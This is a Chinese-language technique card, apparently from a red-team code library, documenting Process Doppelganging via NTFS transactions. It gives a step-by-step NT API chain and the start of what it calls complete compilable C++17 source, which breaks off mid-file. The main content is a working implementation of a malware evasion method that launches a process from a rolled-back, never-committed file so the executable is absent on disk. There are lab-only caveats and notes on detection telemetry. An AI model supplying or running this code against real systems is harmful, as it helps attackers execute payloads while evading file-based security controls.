# Process Doppelganging（TxF 事务）（R-C2X-22）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64（AMD64，本地 NTFS 卷） ｜ 依赖与版本：Windows SDK 10.0.22621、MSVC 19.3x、`KtmW32.lib`、`Userenv.lib`、`kernel32.lib`，`ntdll.dll` 导出运行时 `GetProcAddress` 解析 ｜ 前提与权限：仅已授权隔离靶场或自有测试虚拟机；操作者自备无害 AMD64 PE32+ 测试文件，仅由本卡新建进程，不接触既存进程；目标临时目录须在本地 NTFS 卷且未启用阻止 TxF 事务的组策略/EDR 规则 ｜ 动作：`CreateTransaction → CreateFileTransactedW → NtWriteFile → NtCreateSection(SEC_IMAGE) → NtRollbackTransaction → NtCreateProcessEx(Section) → 构造进程参数 → NtCreateThreadEx → 等待与清理` ｜ 占位符：`<PAYLOAD_PE>`、`<LOG_LEVEL>`、`<CONFIG_FILE>` ｜ 证据状态：文档核对

## 用途与边界

本卡给出 R-C2X-22 的完整可编译 C++17 单文件实现，源文件保存为 `ProcessDoppelganging.cpp`（UTF-8 无 BOM）。程序在 NTFS 事务（TxF / KTM）内创建临时文件并写入自备 `<PAYLOAD_PE>`，在事务仍处于活动态时用 `NtCreateSection(..., SEC_IMAGE, hTransactedFile)` 建立映像节，随后用 `NtRollbackTransaction` 回滚事务，使该文件在磁盘上从未以提交状态存在，而映像节仍然有效；再由 `NtCreateProcessEx` 直接以该节作为主模块创建进程，写进程参数到远程 PEB，最后用 `NtCreateThreadEx` 在载荷 PE 入口启动首线程并等待退出。程序不打开任何既存进程，不下载文件，不联网，不写注册表、服务或计划任务。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：4 层优先级 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏`，`stderr` 输出 JSON Lines，退出码 0–4，错误短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」一节，注释按 [写作规范](../../../../../项目文档/写作规范.md)。本卡只使用 D02 已登记的占位符：`<PAYLOAD_PE>`（path，默认 `./payload/demo.exe`，≤64 MiB）、`<LOG_LEVEL>`（enum，默认 `INFO`）、`<CONFIG_FILE>`（默认 `./cskf.json`）。编译期默认值只是占位符：正式运行必须由命令行、环境变量或 JSON 显式提供 `<PAYLOAD_PE>`，只有宏默认值可用时退出 1（`E_ARG`）。

安全边界与输入条件：

- `<PAYLOAD_PE>` 必须是操作者自备的无害测试 PE（例如自行编译的空控制台 EXE 或只写日志退出的测试程序）。本卡不提供载荷 PE、不提交二进制或样例 PE，也不连接 C2、不绕过 EDR。禁止对系统进程、PPL/受保护进程、第三方软件或生产主机操作。
- 位数与导入约束：本程序、`<PAYLOAD_PE>` 均须为 PE32+ / `IMAGE_FILE_MACHINE_AMD64`（`0x8664`），可选头 `Magic = 0x20B`。`NtCreateProcessEx` + `NtCreateThreadEx` 路径不经过用户态加载器 `LdrpInitializeProcess`，不会解析导入表、延迟导入、CLR 头与 TLS 回调；因此 `<PAYLOAD_PE>` 须为无外部导入、无 CLR、无 TLS 的最小测试 PE，否则校验阶段退出 3（`E_VERIFY`）。补充：入口点由 `NtCreateThreadEx` 直接启动，未经过 `RtlUserThreadStart` 的顶层 SEH 安装，完整 CRT/异常处理依赖的测试程序在该路径下的表现**未实测**。
- TxF 仅存在于 NTFS：Microsoft 明确说明事务性文件操作依赖本地 NTFS 与 KTM；SMB 3.0、CSVFS、ReFS 均不支持 TxF，远程对象返回 `ERROR_TRANSACTIONS_UNSUPPORTED_REMOTE`（`0x106D`）。本卡先用 `GetVolumeInformationW` 检查临时目录所在卷的文件系统名为 `NTFS` 且 `GetDriveTypeW` 为 `DRIVE_FIXED`，不满足时按失败分支退出 3（`E_VERIFY`），不走替代写盘路径。
- Windows 10/11 支持与弃用限制：TxF 自 Windows Vista 起提供，Windows 10/11 仍保留该 API；但 Microsoft 在 [Transactional NTFS (TxF)](https://learn.microsoft.com/en-us/windows/win32/fileio/transactional-ntfs-portal) 与 [Alternatives to using Transactional NTFS](https://learn.microsoft.com/en-us/windows/win32/fileio/deprecation-of-txf) 中声明「TxF 可能在未来 Windows 版本中不可用」，并强烈建议改用替代方案。此外，2017 年后的补丁与较新系统对事务文件创建 `SEC_IMAGE` 节施加了更严格约束，第三方 EDR 或组策略也可能拦截 KTM 事务 API。**较新系统或受策略约束时一律走失败分支**（`NtCreateSection` 非成功 `NTSTATUS` 或 `NtRollbackTransaction` 失败），不尝试回退到 delete-pending 文件（那是 Process Ghosting）或切换非事务写盘。
- 异常清理：`NtCreateProcessEx` 成功且 `NtCreateThreadEx` 尚未成功之前任何一步失败，守卫调用 `TerminateProcess` 结束本卡创建的进程对象并等待回收，关闭 `hThread`、`hProcess`、`hSection`、`hTransaction` 与事务文件句柄；若回滚失败，检查并删除临时路径残留文件。等待超时或子进程失败时同样结束自建测试进程。

### 调用链关键约定与易错点

1. **KTM 事务与 `CreateFileTransactedW` 的句柄语义**：`CreateTransaction(nullptr, nullptr, 0, 0, 0, 0, nullptr)` 返回 KTM 事务句柄，失败返回 `INVALID_HANDLE_VALUE`（不是 `nullptr`），用 `GetLastError` 取 Win32 错误；描述字符串与 `TRANSACTION_DO_NOT_PROMOTE` 等选项在本卡均为 0。`CreateFileTransactedW` 的 `hTransaction` 必须来自同一 `CreateTransaction`，且在事务中新建文件用 `CREATE_NEW`、`GENERIC_READ | GENERIC_WRITE`、`dwShareMode = 0`；`pusMiniVersion` 与 `lpExtendedParameter` 传 `nullptr`。`CreateFileTransactedW` 返回的句柄**不是普通文件句柄**：对它的读写必须保持事务上下文，且必须在提交或回滚**之前**用 `CloseHandle` 关闭，否则 `NtRollbackTransaction` 会失败。KTM 规定：若最后一个事务句柄在提交前被关闭，事务自动回滚。
2. **临时文件的“先创建再删除再事务创建”**：经典实现用 `GetTempFileNameW` 生成唯一路径（该 API 会在磁盘上建一个 0 字节文件），随后在事务里以 `CREATE_ALWAYS` 覆写；回滚后那个 0 字节文件会重新出现，需额外清理。本卡在拿到唯一路径后立即 `DeleteFileW` 删掉占位文件，再以 `CREATE_NEW` 在事务内创建，使回滚后磁盘上确实没有该文件，同时保留 `GetTempFileNameW` 的防重名能力。
3. **`NtCreateSection(SEC_IMAGE)` 必须在回滚之前建立**：`NtCreateSection(&hSection, SECTION_ALL_ACCESS, nullptr, nullptr, PAGE_READONLY, SEC_IMAGE /* 0x01000000 */, hTransactedFile)` 以事务文件的**脏视图**解析 PE 头并建立控制区（Control Area）。`SEC_IMAGE` 要求文件句柄具备可执行映像解析条件，且调用发生在事务仍活动、文件句柄仍打开时；回滚后再对已回滚文件建节在较新 Windows 上通常失败。常见失败码：`STATUS_INVALID_IMAGE_FORMAT`（`0xC000007B`，非合法 PE 或位数不符）、`STATUS_ACCESS_DENIED`（`0xC0000022`，事务视图/权限不满足）、`STATUS_INVALID_PARAMETER`（`0xC000000D`，非 NTFS 或文件句柄不匹配事务）。`MaximumSize` 与 `ObjectAttributes` 传 `nullptr`。
4. **`NtRollbackTransaction` 使磁盘文件不存在却保留 Section**：先 `CloseHandle(hTransactedFile)`，再调用 `NtRollbackTransaction(hTransaction, TRUE)`（`TRUE` 表示等待回滚完成）；成功后 `CloseHandle(hTransaction)`。内核已为该 `SEC_IMAGE` 节引用底层文件对象/数据，目录项撤销不影响已建立的控制区，因此 `hSection` 仍可用来建进程。这一步是区别于普通写盘执行的关键：进程主模块来自一个从未提交的文件，`GetMappedFileNameW` / `QueryFullProcessImageNameW` 与磁盘状态不符。若回滚返回非成功 `NTSTATUS`（例如 `STATUS_TRANSACTION_NOT_ACTIVE`），本程序关闭节并清理临时路径，退出 2 或 4。
5. **由 Section 创建进程与构造参数**：`NtCreateProcessEx(&hProcess, desiredAccess, nullptr, CSKF_NT_CURRENT_PROCESS, PS_INHERIT_HANDLES /* 4 */, hSection, nullptr, nullptr, FALSE)` 创建的是进程对象，尚未创建线程；`ParentProcess` 用伪句柄 `(HANDLE)-1`，`InJob = FALSE`，`DebugPort`/`ExceptionPort` 为 `nullptr`。随后 `NtQueryInformationProcess(ProcessBasicInformation = 0)` 取 `PebBaseAddress`，`NtReadVirtualMemory` 读 x64 PEB（`ImageBaseAddress` 在 `+0x10`，`ProcessParameters` 在 `+0x20`）。用 `CreateEnvironmentBlock` + `RtlCreateProcessParametersEx(..., RTL_USER_PROC_PARAMS_NORMALIZED /* 0x1 */)` 构造归一化参数：归一化后 UNICODE_STRING 的 `Buffer` 是指针相对参数块基址的偏移，故把参数块与环境块按**与本地相同的虚拟地址**写入远程进程，再只改远程 PEB 的 `ProcessParameters` 一个指针即可，无需重算内部偏移。同地址 `VirtualAllocEx` 因分配粒度对齐而可能失败，失败即退出 2，不在本卡实现复杂重定位。
6. **`NtCreateThreadEx` 入口定位**：`entryVa = (ULONG_PTR)peb.ImageBaseAddress + OptionalHeader.AddressOfEntryPoint`，作为 `StartRoutine` 传给 `NtCreateThreadEx`；`Argument` 为 `nullptr`，`CreateFlags = 0`、`ZeroBits = 0`、`StackSize = 0`、`MaximumStackSize = 0`、`AttributeList = nullptr`。由于 `NtCreateProcessEx` 映射的映像按首选基址加载，`peb.ImageBaseAddress` 由内核在映射该 `SEC_IMAGE` 时确定，直接从远程 PEB 读取即可，禁止硬编码；若 `STATUS_IMAGE_MACHINE_TYPE_MISMATCH`（`0xC000012F`）说明位数不符，已在 PE 校验阶段拦截。
7. **与 Process Ghosting 的差别**：两者都得到“内存有映像、磁盘无文件”的进程，且都使用 `NtCreateSection(SEC_IMAGE)` + `NtCreateProcessEx` + `NtCreateThreadEx`。差别在磁盘对象的消隐方式：Doppelganging 用 KTM 事务写文件并 `RollbackTransaction` 撤销目录项，观测重点是 `CreateTransaction`/`CreateFileTransacted` 与 KTM 事务遥测；Process Ghosting 用 `NtSetInformationFile(FileDispositionInformation)` 置删除挂起标志、写文件、建节后 `NtClose` 触发删除，观测重点是 `NtSetInformationFile` 与 `FileDispositionInformation`。此外，Ghosting 的文件在关闭句柄前曾处于“已创建、待删除”状态，Doppelganging 的文件从未以提交状态可见。对照库内 [process_ghosting/main.cpp](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/main.cpp) 与 [拆解注释](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)。
8. **失败分支与退出码语义**：TxF 不可用、非 NTFS、PE 校验失败、显式未提供 `<PAYLOAD_PE>` 都在早期拒绝，不创建任何事务或进程；`NtCreateSection`/`NtRollbackTransaction`/`NtCreateProcessEx`/`NtCreateThreadEx` 返回 `STATUS_ACCESS_DENIED` 或 Win32 `ERROR_ACCESS_DENIED` 归退出码 4（`E_PERM`）；其余非成功 `NTSTATUS` 归退出码 2（`E_INTERNAL`）；等待子进程超时归 2（`E_TIMEOUT`）；子进程退出码非 0 归 2（`E_INTERNAL`）。`--selftest` 只做配置合并、路径护栏、NTFS 检查与 PE 头校验，不调用任何 TxF/NT 进程 API。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<PAYLOAD_PE>` | path，默认 `./payload/demo.exe`；≤64 MiB；不提交二进制 | `payload_pe` | `CSKF_PAYLOAD_PE` | `CSKF_PAYLOAD_PE_DEFAULT` | `--payload` | 事务内写入并映射为 `SEC_IMAGE` 的自备无害 AMD64 PE32+ 测试文件，须无外部导入/CLR/TLS |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤级别，低于该级别不写 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |

本卡自有程序选项（不是 D02 占位符）：`--wait-ms 100..600000`（默认 `5000`，只从命令行读取）、`--selftest`（只校验配置合并、路径护栏、NTFS 卷与 PE 头并输出样例日志行，不调用 `CreateTransaction` 及任何进程 API）、`--help`（打印用法退出 0）。正式运行时 `<PAYLOAD_PE>` 至少有一处来自命令行、环境变量或 JSON；只有编译期默认值可用时退出 1（`E_ARG`）。`--wait-ms` 非整数或越界归 1（`E_ARG`）；JSON 语法错误、BOM、重复键、非 UTF-8、顶层非对象归 3（`E_JSON`）；JSON 字段类型不符归 3（`E_VERIFY`）。

隔离靶场用的 `cskf.json` 示例（仅两个字段）：

```json
{
  "payload_pe": "./payload/demo.exe",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场的临时目录使用；`payload_pe` 换成操作者自备无害测试 PE，AMD64 PE32+ 且无外部导入；该文件不含真实地址、凭据与主机信息，测试后删除，不提交入库；非 ASCII 路径建议经此 JSON 提供（Windows 下 `main(int, char**)` 的命令行与环境变量按 ANSI 代码页传入）。
检测/噪声：读取配置文件本身不产生目标侧改动；配置内容不写入日志（`config.loaded` 只含路径与日志级别），未知字段只记一次计数告警，不打印字段名与字段值。

配置注入示例（只在隔离靶场当前会话临时设置，不写入用户级或系统级环境变量）：PowerShell `$env:CSKF_PAYLOAD_PE='C:\CSKF\lab\demo.exe'; $env:CSKF_LOG_LEVEL='DEBUG'`，Bash `export CSKF_PAYLOAD_PE='C:\CSKF\lab\demo.exe' CSKF_LOG_LEVEL=DEBUG`；编译宏示例 `cl ... /DCSKF_PAYLOAD_PE_DEFAULT=\"C:\\CSKF\\lab\\demo.exe\" /DCSKF_LOG_LEVEL_DEFAULT=\"INFO\"`（Bash 下单引号包住含双引号的宏值）。优先级：`--payload p2.exe` 覆盖 `CSKF_PAYLOAD_PE=p1.exe`，后者覆盖 JSON 的 `payload_pe` 与宏默认值；`--selftest` 可在不创建事务与进程的前提下确认最终取值。

日志字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `doppel`）、`event`、`session_id`（固定空串）、`task_id`（固定空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`fatal`、`selftest.begin`、`selftest.log`、`selftest.ok`、`fs.ntfs`、`pe.payload`、`api.resolved`、`tx.create`、`temp.delete`、`file.transacted`、`file.write`、`section.image`、`file.close`、`tx.rollback`、`process.create`、`peb.read`、`params.build`、`params.copy`、`peb.update`、`thread.create`、`process.exited`、`terminate.ok`。

一条虚构的成功流程日志示例（时间戳、路径、基址与字节数均为示意值，不是实测输出；实际日志中反斜杠按 JSON 转义为 `\\`）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"doppel","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: payload=C:\\CSKF\\lab\\demo.exe wait_ms=5000 log_level=INFO selftest=0"}
{"ts":"2026-12-22T08:00:00.125Z","level":"INFO","component":"doppel","event":"fs.ntfs","session_id":"","task_id":"","rc":0,"msg":"temp volume verified: fs=NTFS drive=fixed"}
{"ts":"2026-12-22T08:00:00.128Z","level":"INFO","component":"doppel","event":"pe.payload","session_id":"","task_id":"","rc":0,"msg":"payload PE32+ AMD64 verified: size_of_image=0x10000 sections=4 entry_rva=0x1000"}
{"ts":"2026-12-22T08:00:00.130Z","level":"INFO","component":"doppel","event":"tx.create","session_id":"","task_id":"","rc":0,"msg":"KTM transaction created"}
{"ts":"2026-12-22T08:00:00.133Z","level":"INFO","component":"doppel","event":"section.image","session_id":"","task_id":"","rc":0,"msg":"SEC_IMAGE section created from transacted file"}
{"ts":"2026-12-22T08:00:00.135Z","level":"INFO","component":"doppel","event":"tx.rollback","session_id":"","task_id":"","rc":0,"msg":"transaction rolled back, section retained"}
{"ts":"2026-12-22T08:00:00.138Z","level":"INFO","component":"doppel","event":"process.create","session_id":"","task_id":"","rc":0,"msg":"process created from section: pid=1234"}
{"ts":"2026-12-22T08:00:00.142Z","level":"INFO","component":"doppel","event":"thread.create","session_id":"","task_id":"","rc":0,"msg":"initial thread created: entry=0x140001000"}
{"ts":"2026-12-22T08:00:00.210Z","level":"INFO","component":"doppel","event":"process.exited","session_id":"","task_id":"","rc":0,"msg":"child exited: exit_code=0"}
```
条件：日志中的路径与地址只用于说明字段含义，不记入正式卡文档或提交记录；`stderr` 重定向到文件时只保留在当前用户可读写的隔离目录，测试后删除。
检测/噪声：日志只含路径、PE 元信息、NTSTATUS、Win32 错误码、读写字节数与退出码，不写 PE 内容、哈希原文或任何凭据；按 D02 第 4.3 节脱敏。

下面给出完整、自包含、可直接用 MSVC x64 编译的单文件 C++17 源码（不依赖自定义头文件；ntdll 函数原型随卡给出，不在源码中硬编码真实地址与占位符对应值）。

```cpp
// Process Doppelganging（TxF 事务）— R-C2X-22；自备无害 AMD64 PE32+ 测试文件，仅由本卡新建进程。
// 依赖 Windows SDK 10.0.22621 / MSVC 19.3x / KtmW32.lib / Userenv.lib；ntdll 导出运行时解析。
// 编译：cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ProcessDoppelganging.cpp KtmW32.lib Userenv.lib
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00
#endif
#include <windows.h>
#include <winnt.h>
#include <ktmw32.h>
#include <userenv.h>
#include <algorithm>
#include <cctype>
#include <cstddef>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include <fstream>
#include <iterator>
#include <map>
#include <string>
#include <vector>
#pragma comment(lib, "KtmW32.lib")
#pragma comment(lib, "Userenv.lib")

// 编译期默认值只是 D02 占位符；正式运行须由命令行 / CSKF_* 环境变量 / JSON 显式提供。
#ifndef CSKF_PAYLOAD_PE_DEFAULT
#define CSKF_PAYLOAD_PE_DEFAULT "./payload/demo.exe"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif

// 自定义最小 NT 结构：避免引入 winternl.h 与 winnt.h 的类型重定义冲突。
// x64 ABI 偏移：PEB.ImageBaseAddress=+0x10，PEB.ProcessParameters=+0x20。
typedef struct _CSKF_UNICODE_STRING { USHORT Length, MaximumLength; PWSTR Buffer; } CSKF_UNICODE_STRING, *PCSKF_UNICODE_STRING;
typedef struct _CSKF_OBJECT_ATTRIBUTES {
    ULONG Length; HANDLE RootDirectory; PCSKF_UNICODE_STRING ObjectName;
    ULONG Attributes; PVOID SecurityDescriptor, SecurityQualityOfService;
} CSKF_OBJECT_ATTRIBUTES, *PCSKF_OBJECT_ATTRIBUTES;
typedef struct _CSKF_IO_STATUS_BLOCK { union { NTSTATUS Status; PVOID Pointer; }; ULONG_PTR Information; } CSKF_IO_STATUS_BLOCK, *PCSKF_IO_STATUS_BLOCK;
typedef struct _CSKF_PROCESS_BASIC_INFORMATION {
    NTSTATUS ExitStatus; PVOID PebBaseAddress; ULONG_PTR AffinityMask;
    LONG BasePriority; ULONG_PTR UniqueProcessId, InheritedFromUniqueProcessId;
} CSKF_PROCESS_BASIC_INFORMATION;
typedef struct _CSKF_PEB_MIN {
    BYTE InheritedAddressSpace, ReadImageFileExecOptions, BeingDebugged, BitField;
    HANDLE Mutant; PVOID ImageBaseAddress, Ldr, ProcessParameters;
} CSKF_PEB_MIN;
typedef struct _CSKF_RTL_DRIVE_LETTER_CURDIR { USHORT Flags, Length; ULONG Time; CSKF_UNICODE_STRING DosPath; } CSKF_RTL_DRIVE_LETTER_CURDIR;
// 与 ntdll!RTL_USER_PROCESS_PARAMETERS（x64）头部布局一致，直到 EnvironmentSize。
typedef struct _CSKF_RTL_USER_PROCESS_PARAMETERS {
    ULONG MaximumLength, Length, Flags, DebugFlags;
    HANDLE ConsoleHandle; ULONG ConsoleFlags;
    HANDLE StandardInput, StandardOutput, StandardError;
    CSKF_UNICODE_STRING CurrentDirectoryPath; HANDLE CurrentDirectoryHandle;
    CSKF_UNICODE_STRING DllPath, ImagePathName, CommandLine;
    PVOID Environment;
    ULONG StartingX, StartingY, CountX, CountY, CountCharsX, CountCharsY, FillAttribute;
    ULONG WindowFlags, ShowWindowFlags;
    CSKF_UNICODE_STRING WindowTitle, DesktopInfo, ShellInfo, RuntimeData;
    CSKF_RTL_DRIVE_LETTER_CURDIR CurrentDirectores[32];
    ULONG_PTR EnvironmentSize, EnvironmentVersion;
} CSKF_RTL_USER_PROCESS_PARAMETERS, *PCSKF_RTL_USER_PROCESS_PARAMETERS;

#define CSKF_NT_CURRENT_PROCESS ((HANDLE)(LONG_PTR)-1)
#define CSKF_STATUS_SUCCESS ((NTSTATUS)0x00000000L)
#define CSKF_STATUS_ACCESS_DENIED ((NTSTATUS)0xC0000022L)
#define CSKF_STATUS_INVALID_HANDLE ((NTSTATUS)0xC0000008L)
#define CSKF_SEC_IMAGE 0x01000000UL
#define CSKF_PS_INHERIT_HANDLES 0x00000004UL
#define CSKF_RTL_USER_PROC_PARAMS_NORMALIZED 0x00000001UL

// 动态解析的 ntdll 函数原型（与 Windows x64 原生 ABI 一致，均使用 NTAPI 调用约定）。
using NtWriteFile_t = NTSTATUS (NTAPI *)(HANDLE FileHandle, HANDLE Event, PVOID ApcRoutine, PVOID ApcContext,
    PCSKF_IO_STATUS_BLOCK IoStatusBlock, PVOID Buffer, ULONG Length, PLARGE_INTEGER ByteOffset, PULONG Key);
using NtCreateSection_t = NTSTATUS (NTAPI *)(PHANDLE SectionHandle, ACCESS_MASK DesiredAccess,
    PCSKF_OBJECT_ATTRIBUTES ObjectAttributes, PLARGE_INTEGER MaximumSize,
    ULONG SectionPageProtection, ULONG AllocationAttributes, HANDLE FileHandle);
using NtRollbackTransaction_t = NTSTATUS (NTAPI *)(HANDLE TransactionHandle, BOOLEAN Wait);
using NtCreateProcessEx_t = NTSTATUS (NTAPI *)(PHANDLE ProcessHandle, ACCESS_MASK DesiredAccess,
    PCSKF_OBJECT_ATTRIBUTES ObjectAttributes, HANDLE ParentProcess, ULONG Flags,
    HANDLE SectionHandle, HANDLE DebugPort, HANDLE ExceptionPort, BOOLEAN InJob);
using NtQueryInformationProcess_t = NTSTATUS (NTAPI *)(HANDLE ProcessHandle, ULONG ProcessInformationClass,
    PVOID ProcessInformation, ULONG ProcessInformationLength, PULONG ReturnLength);
using NtReadVirtualMemory_t = NTSTATUS (NTAPI *)(HANDLE ProcessHandle, PVOID BaseAddress, PVOID Buffer,
    SIZE_T NumberOfBytesToRead, PSIZE_T NumberOfBytesRead);
using NtWriteVirtualMemory_t = NTSTATUS (NTAPI *)(HANDLE ProcessHandle, PVOID BaseAddress, PVOID Buffer,
    SIZE_T NumberOfBytesToWrite, PSIZE_T NumberOfBytesWritten);
using NtCreateThreadEx_t = NTSTATUS (NTAPI *)(PHANDLE ThreadHandle, ACCESS_MASK DesiredAccess,
    PCSKF_OBJECT_ATTRIBUTES ObjectAttributes, HANDLE ProcessHandle, PVOID StartRoutine, PVOID Argument,
    ULONG CreateFlags, ULONG_PTR ZeroBits, SIZE_T StackSize, SIZE_T MaximumStackSize, PVOID AttributeList);
using RtlCreateProcessParametersEx_t = NTSTATUS (NTAPI *)(PCSKF_RTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PCSKF_UNICODE_STRING ImagePathName, PCSKF_UNICODE_STRING DllPath, PCSKF_UNICODE_STRING CurrentDirectory,
    PCSKF_UNICODE_STRING CommandLine, PVOID Environment, PCSKF_UNICODE_STRING WindowTitle,
    PCSKF_UNICODE_STRING DesktopInfo, PCSKF_UNICODE_STRING ShellInfo, PCSKF_UNICODE_STRING RuntimeData, ULONG Flags);
using RtlDestroyProcessParameters_t = VOID (NTAPI *)(PCSKF_RTL_USER_PROCESS_PARAMETERS);

struct NtApi {
    HMODULE hNtdll = nullptr;
    NtWriteFile_t pNtWriteFile = nullptr;
    NtCreateSection_t pNtCreateSection = nullptr;
    NtRollbackTransaction_t pNtRollbackTransaction = nullptr;
    NtCreateProcessEx_t pNtCreateProcessEx = nullptr;
    NtQueryInformationProcess_t pNtQueryInformationProcess = nullptr;
    NtReadVirtualMemory_t pNtReadVirtualMemory = nullptr;
    NtWriteVirtualMemory_t pNtWriteVirtualMemory = nullptr;
    NtCreateThreadEx_t pNtCreateThreadEx = nullptr;
    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx = nullptr;
    RtlDestroyProcessParameters_t pRtlDestroyProcessParameters = nullptr;
};

// 资源守卫：任何失败路径按「线程 → 进程 → 节 → 事务文件 → 事务」顺序关闭，
// 保留 txPath 供清理函数检查是否有回滚后残留的 0 字节文件。
struct CleanupState {
    HANDLE hFile = INVALID_HANDLE_VALUE;
    HANDLE hTransaction = INVALID_HANDLE_VALUE;
    HANDLE hSection = nullptr;
    HANDLE hProcess = nullptr;
    HANDLE hThread = nullptr;
    PVOID  env = nullptr;
    PCSKF_RTL_USER_PROCESS_PARAMETERS params = nullptr;
    std::wstring txPath;
    bool processCreated = false;

    void close_all() {
        if (hThread)      { CloseHandle(hThread); hThread = nullptr; }
        if (hProcess)     { CloseHandle(hProcess); hProcess = nullptr; }
        if (hSection)     { CloseHandle(hSection); hSection = nullptr; }
        if (hFile != INVALID_HANDLE_VALUE) { CloseHandle(hFile); hFile = INVALID_HANDLE_VALUE; }
        if (hTransaction != INVALID_HANDLE_VALUE) { CloseHandle(hTransaction); hTransaction = INVALID_HANDLE_VALUE; }
        if (params && api.pRtlDestroyProcessParameters) api.pRtlDestroyProcessParameters(params);
        params = nullptr;
        if (env) { DestroyEnvironmentBlock(env); env = nullptr; }
        if (!txPath.empty() && GetFileAttributesW(txPath.c_str()) != INVALID_FILE_ATTRIBUTES) {
            DeleteFileW(txPath.c_str());
        }
        txPath.clear();
    }
    NtApi api;
};

static CleanupState g_state;

// ---------------------------------------------------------------------------
// D02 第 4 节 JSON Lines 日志：固定字段每行必出，可选字段不适用时省略。
// ---------------------------------------------------------------------------
enum class LogLevel { DEBUG = 0, INFO = 1, WARN = 2, ERROR = 3 };
static LogLevel g_minLevel = LogLevel::INFO;

static bool level_from_str(const std::string& s, LogLevel& out) {
    if (s == "DEBUG") { out = LogLevel::DEBUG; return true; }
    if (s == "INFO")  { out = LogLevel::INFO;  return true; }
    if (s == "WARN")  { out = LogLevel::WARN;  return true; }
    if (s == "ERROR") { out = LogLevel::ERROR; return true; }
    return false;
}

static std::string json_escape(const std::string& in, size_t maxChars = 256) {
    std::string out;
    for (size_t i = 0; i < in.size() && i < maxChars; ++i) {
        unsigned char c = static_cast<unsigned char>(in[i]);
        if (c == '\\' || c == '"') { out += '\\'; out += static_cast<char>(c); }
        else if (c == '\n') out += "\\n";
        else if (c == '\r') out += "\\r";
        else if (c == '\t') out += "\\t";
        else if (c < 0x20) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
        else out += static_cast<char>(c);
    }
    return out;
}

static std::string utc_now() {
    SYSTEMTIME st; GetSystemTime(&st);
    char buf[48];
    std::snprintf(buf, sizeof(buf), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
        st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, st.wMilliseconds);
    return buf;
}

// rc 取 D02 第 5.1 节 0–4 分类值；session_id/task_id 本卡无上下文，固定空串。
static void log_line(LogLevel level, const char* event, int rc,
                     const std::string& msg, const std::string& err = "",
                     long long bytes = -1, long long duration_ms = -1) {
    if (static_cast<int>(level) < static_cast<int>(g_minLevel)) return;
    const char* lv = level == LogLevel::DEBUG ? "DEBUG" : level == LogLevel::INFO ? "INFO" :
                     level == LogLevel::WARN  ? "WARN"  : "ERROR";
    std::string line = "{\"ts\":\"" + utc_now() + "\",\"level\":\"" + lv +
        "\",\"component\":\"doppel\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + json_escape(msg) + "\"";
    if (!err.empty()) line += ",\"err\":\"" + json_escape(err) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (duration_ms >= 0) line += ",\"duration_ms\":" + std::to_string(duration_ms);
    line += "}\n";
    std::fputs(line.c_str(), stderr);
    std::fflush(stderr);
}

static std::string hex_nt(NTSTATUS v) {
    char b[16]; std::snprintf(b, sizeof(b), "%x", static_cast<unsigned>(v)); return b;
}
static const char* rc_short(int rc) {
    return rc == 4 ? "E_PERM" : rc == 3 ? "E_VERIFY" : rc == 2 ? "E_INTERNAL" : rc == 1 ? "E_ARG" : "E_OK";
}
static int fail(LogLevel level, const char* event, int rc, const char* shortCode,
                const std::string& msg) {
    log_line(level, event, rc, msg, std::string(shortCode ? shortCode : rc_short(rc)) + ": " + msg);
    g_state.close_all();
    return rc;
}

// ---------------------------------------------------------------------------
// 最小严格 JSON 对象解析器（RFC 8259）：拒绝 BOM、非 UTF-8、重复键、尾随逗号与尾随内容。
// 只消费本卡用到的字符串字段，其余合法值递归跳过并计数告警，不打印字段名与字段值。
// ---------------------------------------------------------------------------
struct JVal { bool isString = false; std::string str; };

static bool valid_utf8(const std::string& s) {
    for (size_t i = 0; i < s.size();) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
